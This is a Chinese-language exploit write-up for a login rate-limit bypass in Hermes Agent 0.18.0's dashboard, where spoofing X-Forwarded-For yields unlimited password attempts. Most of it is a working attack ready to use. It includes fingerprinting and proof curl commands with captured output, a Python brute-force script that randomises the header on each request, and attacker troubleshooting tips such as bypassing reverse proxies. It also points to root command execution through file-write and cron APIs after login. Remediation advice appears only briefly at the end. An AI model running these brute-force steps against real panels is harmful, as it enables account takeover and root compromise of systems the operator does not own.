# Hermes Agent 0.18.0：登录限速以自报 X-Forwarded-For 为唯一计数键（可绕过 → 口令无限爆破）

## 0. 一句话

`POST /auth/password-login` 的失败计数按 `X-Forwarded-For` 的值分桶（每桶 10 次 / 60s），
服务端不校验真实来源 IP，也不把 username 并入 key。**每请求换一个新 XFF 就是每请求一个新的满额桶**，
60s 限速可被完全绕过，admin 口令可无限次尝试。

## 1. 前置条件

- 能访问 Hermes 面板 3000 端口：
  - 面板监听 `0.0.0.0:3000` → 内网直连；
  - 只监听 `127.0.0.1:3000` → 必须先有宿主命令执行（webshell / SSH / 其他 RCE 通道），
    在宿主上 `curl 127.0.0.1:3000`（本条的实测就是这样做的：root phpcmd 会话在 loopback 发起）。
- 已知或待枚举的用户名（默认 `admin`）。
- 请求必须是 `Content-Type: application/json`，字段名 `provider` / `username` / `password` / `next`。

## 2. 指纹（未认证即可）

```bash
curl -s http://TARGET:3000/api/status
# {"version":"0.18.0","auth_required":true,"auth_providers":["basic"],"gateway_running":true,...}
curl -s http://TARGET:3000/ | grep -o '<title>[^<]*</title>'   # <title>Hermes Agent - Dashboard</title>
```

## 3. 判定实验（三步，缺一不可）

### 3.1 证明限额真实存在（阴性对照）

固定 `X-Forwarded-For: 10.9.9.210`，连发 10 次错口令：

```bash
for i in $(seq 1 11); do
  curl -s -o /dev/null -w "%{http_code}\n" --noproxy '*' \
    -X POST http://127.0.0.1:3000/auth/password-login \
    -H 'Content-Type: application/json' \
    -H 'X-Forwarded-For: 10.9.9.210' \
    -d '{"provider":"basic","username":"admin","password":"wrong'"$i"'","next":"/"}'
done
```

实测回显：

```
401 401 401 401 401 401 401 401 401 401 429
```

第 11 发：`{"detail":"Too many login attempts. Try again shortly."}`

边界复核（换另一个固定 XFF，连发 15 次）序列恒为 **401×10 + 429×5**，锁点固定在第 11 发
—— 说明窗口是 60s、桶容量是 10。

### 3.2 证明计数键可伪造（绕过成立）

在同一 60s 窗口内，换一个**从未用过**的 XFF 单发：

```bash
curl -i -s --noproxy '*' -X POST http://127.0.0.1:3000/auth/password-login \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 10.9.9.212' \
  -d '{"provider":"basic","username":"admin","password":"<口令>","next":"/"}'
```

实测：

```
HTTP/1.1 200 OK
set-cookie: hermes_session_at="<REDACTED>"; HttpOnly; Max-Age=43200
{"ok":true,"next":"/"}
```

即：**上一个 XFF 已被 429 锁死，换头后立刻恢复满额 10 次并直接用正确口令登录成功**。

### 3.3 计数键来源的铁证（有宿主文件读权限时）

```bash
tail -n 5 /root/.hermes/logs/dashboard-auth.log
```

实测原文：

```json
{"event":"login_failure","reason":"rate_limited","ip":"10.9.9.211"}
{"event":"login_success","user_id":"admin","ip":"10.9.9.212"}
```

日志里的 `ip` 就是客户端自报的 XFF 值 —— 服务端没有做真实来源还原/校验。

## 4. 会话可用性确认

```bash
curl -s -b 'hermes_session_at=<REDACTED>' http://127.0.0.1:3000/api/status
# 200 {"version":"0.18.0","auth_required":true,"gateway_running":true}
curl -s -b 'hermes_session_at=<REDACTED>' http://127.0.0.1:3000/api/auth/me
# {"user_id":"admin","display_name":"admin","provider":"basic"}
```

拿到会话后即接面板的 root 执行面（`/api/fs/write-text` + `/api/cron/jobs`，进程以 root 运行），
详见同产品条目 `hermes-agent-dashboard-default-admin-admin-root-panel-takeov`。

## 5. 批量爆破写法（每次请求换 XFF）

```python
import json, random, urllib.request, urllib.error

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def rnd_ip():
    return "%d.%d.%d.%d" % (random.randint(11, 222), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))

def try_login(base, user, pwd):
    xff = rnd_ip()                      # 每次请求都是全新桶
    body = json.dumps({"provider": "basic", "username": user,
                       "password": pwd, "next": "/"}).encode()
    req = urllib.request.Request(base + "/auth/password-login", data=body, method="POST",
                                 headers={"Content-Type": "application/json",
                                          "X-Forwarded-For": xff,
                                          "X-Real-IP": xff})
    try:
        with OPENER.open(req, timeout=20) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), r.headers.get("set-cookie")
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), None
    except Exception as e:
        return -1, str(e), None

# 判读：200 + set-cookie hermes_session_at = 命中；401 = 口令错，继续；429 = 你的 XFF 被复用了，换随机源
```

建议 5–10 req/s；虽然应用层不限速，但连接层/宿主的 conntrack 仍可能被打爆。

## 6. 失败时的常见原因（判据排查）

| 现象 | 原因 |
|---|---|
| 换 XFF 仍 429 | 前面有反代/CDN **覆盖**了 XFF（回源时会重写），你设的头无效；应绕过反代直连源站端口，或在宿主 loopback 上打 |
| 换 XFF 仍 429，且无反向代理 | 应用把「真实对端 IP」做 key 且用 `--noproxy` 直连；说明该实例已修复，本条不适用 |
| 一直 401 且日志 `ip` 是你设的假值 | 绕过成功，只是口令错 —— 继续跑字典，这条路本身没问题 |
| 400/422 | `Content-Type` 不是 `application/json`，或字段名写成 `user`/`pass`；`provider` 必须是 `"basic"` |
| 200 但无 `hermes_session_at` | 通常不是登录接口，检查是否被前置反代改写到别的路径 |
| 429 但响应体不是 `Too many login attempts...` | 命中的是上游 WAF/网关的限速，不是面板自身逻辑，别把两件事混判 |

## 7. 同一漏洞的其他探测面

- 换 `X-Real-IP` / `Client-IP` / `X-Originating-IP` / `Forwarded: for=` 做交叉验证，确认哪些头被采信
  （Hermes 0.18.0 实测采信 `X-Forwarded-For`，日志 ip 字段即其值）。
- 反向验证：不带任何 XFF 时，服务端以真实对端 IP 为 key —— 此时 10 次后必 429，
  可作为「限速确实存在」的基线，避免把「本来就没有限速」误报为绕过。

## 8. 修复建议

1. 计数键改用**真实对端 IP + username** 双键；只信任可信反代写入的 XFF，并在入口剥离客户端自带的同名头。
2. 账户级锁定 / 指数退避，不要只按 IP 计数。
3. 禁用出厂默认口令，强制强口令 + MFA。
4. 面板不以 root 运行，3000 不暴露到不可信网络；`/api/fs/*` 加路径白名单，cron script 限定受控目录。

## 9. 实测边界（本环境）

- 宿主 loopback 发起，全程 curl，约 40 发请求，未见连接层封禁。
- 10 个常见口令变体全部 401，最终 `admin/admin`（出厂默认）命中。
- 该面板实例的既有 cron job 以 root 运行、`last_status=ok`，证明登录后的执行面是 root 权限。
